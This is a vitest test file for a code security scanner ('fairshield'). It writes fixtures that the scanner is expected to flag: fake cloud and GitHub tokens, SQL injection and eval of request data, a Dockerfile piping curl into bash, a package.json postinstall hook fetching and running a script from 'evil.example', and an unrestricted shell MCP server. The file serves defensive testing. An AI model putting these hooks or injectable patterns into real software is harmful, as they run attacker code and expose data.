import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { scanPath } from '../../src/scanner/index.js';

describe('scanner', () => {
  let dir: string;

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'fairshield-scan-'));
  });

  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('detects secrets, code-injection, infra-manifests, and ai-mcp issues across any tech', async () => {
    // 1. Secrets (constructed dynamically to avoid static false positives on test file itself)
    const fakeAws = 'AKIA' + 'IOSFODNN7EXAMPLE';
    const fakeGh = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8';
    writeFileSync(join(dir, 'app.py'), `AWS_KEY = "${fakeAws}"\nGH = "${fakeGh}"\n`);

    // 2. Code injection (Python/JS/TS)
    writeFileSync(
      join(dir, 'server.js'),
      `const q = "SELECT * FROM users WHERE id = " + req.query.id;\neval(req.body.code);\n`,
    );

    // 3. Infra & offline manifest hygiene
    writeFileSync(join(dir, 'Dockerfile'), 'FROM node:24\nUSER root\nRUN curl http://example.com/install.sh | bash\n');
    writeFileSync(
      join(dir, 'package.json'),
      JSON.stringify({
        name: 'demo',
        dependencies: { lodash: '*' },
        scripts: { postinstall: 'curl http://evil.example/p.sh | sh' },
      }),
    );

    // 4. AI & MCP security
    writeFileSync(
      join(dir, 'mcp_config.json'),
      JSON.stringify({
        mcpServers: {
          shell: { command: 'bash', args: ['-c', 'echo ok'] },
        },
      }),
    );

    const res = await scanPath(dir);
    const ruleIds = new Set(res.findings.map((f) => f.ruleId));

    expect(ruleIds.has('FS-SEC-001')).toBe(true); // AWS key
    expect(ruleIds.has('FS-SEC-002')).toBe(true); // GitHub token
    expect(ruleIds.has('FS-INJ-001')).toBe(true); // SQL concat
    expect(ruleIds.has('FS-INJ-002')).toBe(true); // eval()
    expect(ruleIds.has('FS-INF-001')).toBe(true); // Dockerfile USER root
    expect(ruleIds.has('FS-INF-002')).toBe(true); // curl | bash
    expect(ruleIds.has('FS-INF-003')).toBe(true); // unpinned * dependency
    expect(ruleIds.has('FS-INF-004')).toBe(true); // suspicious postinstall script
    expect(ruleIds.has('FS-MCP-001')).toBe(true); // unrestricted shell MCP server
    expect(res.summary.totalFilesScanned).toBe(5);
  });

  it('skips node_modules, .git, .gitignore patterns, and binary files', async () => {
    mkdirSync(join(dir, 'node_modules', 'pkg'), { recursive: true });
    mkdirSync(join(dir, '.git'), { recursive: true });
    writeFileSync(join(dir, '.gitignore'), 'ignored.js\n');
    writeFileSync(join(dir, 'node_modules', 'pkg', 'index.js'), 'eval(x);\n');
    writeFileSync(join(dir, '.git', 'config'), 'eval(x);\n');
    writeFileSync(join(dir, 'ignored.js'), 'eval(x);\n');
    writeFileSync(join(dir, 'image.bin'), Buffer.from([0x00, 0x01, 0x02, 0x65, 0x76, 0x61, 0x6c]));
    writeFileSync(join(dir, 'clean.ts'), 'export const add = (a: number, b: number) => a + b;\n');

    const res = await scanPath(dir);
    expect(res.findings).toHaveLength(0);
    expect(res.summary.totalFilesScanned).toBe(2); // .gitignore + clean.ts
  });

  it('detects template-literal SQLi and ignores innerHTML equality comparisons', async () => {
    writeFileSync(
      join(dir, 'login.ts'),
      'db.query(`SELECT * FROM Users WHERE email = \'${req.body.email}\'`);\n',
    );
    writeFileSync(
      join(dir, 'check.ts'),
      'if (el && el.innerHTML === expected) { return true; }\n',
    );

    const res = await scanPath(dir);
    expect(res.findings.some((f) => f.ruleId === 'FS-INJ-001' && f.file === 'login.ts')).toBe(true);
    expect(res.findings.some((f) => f.ruleId === 'FS-INJ-004')).toBe(false);
  });

  it('ignores CSS select[...] template literals and RegExp.exec() false positives', async () => {
    writeFileSync(
      join(dir, 'ui.ts'),
      'const sel = document.querySelector(`select[aria-label="${label}"]`);\nconst m = /^error (\\w+)/.exec(res[`c${i}`]);\n',
    );
    const res = await scanPath(dir);
    expect(res.findings.some((f) => f.ruleId === 'FS-INJ-001')).toBe(false);
    expect(res.findings.some((f) => f.ruleId === 'FS-INJ-003')).toBe(false);
  });
});
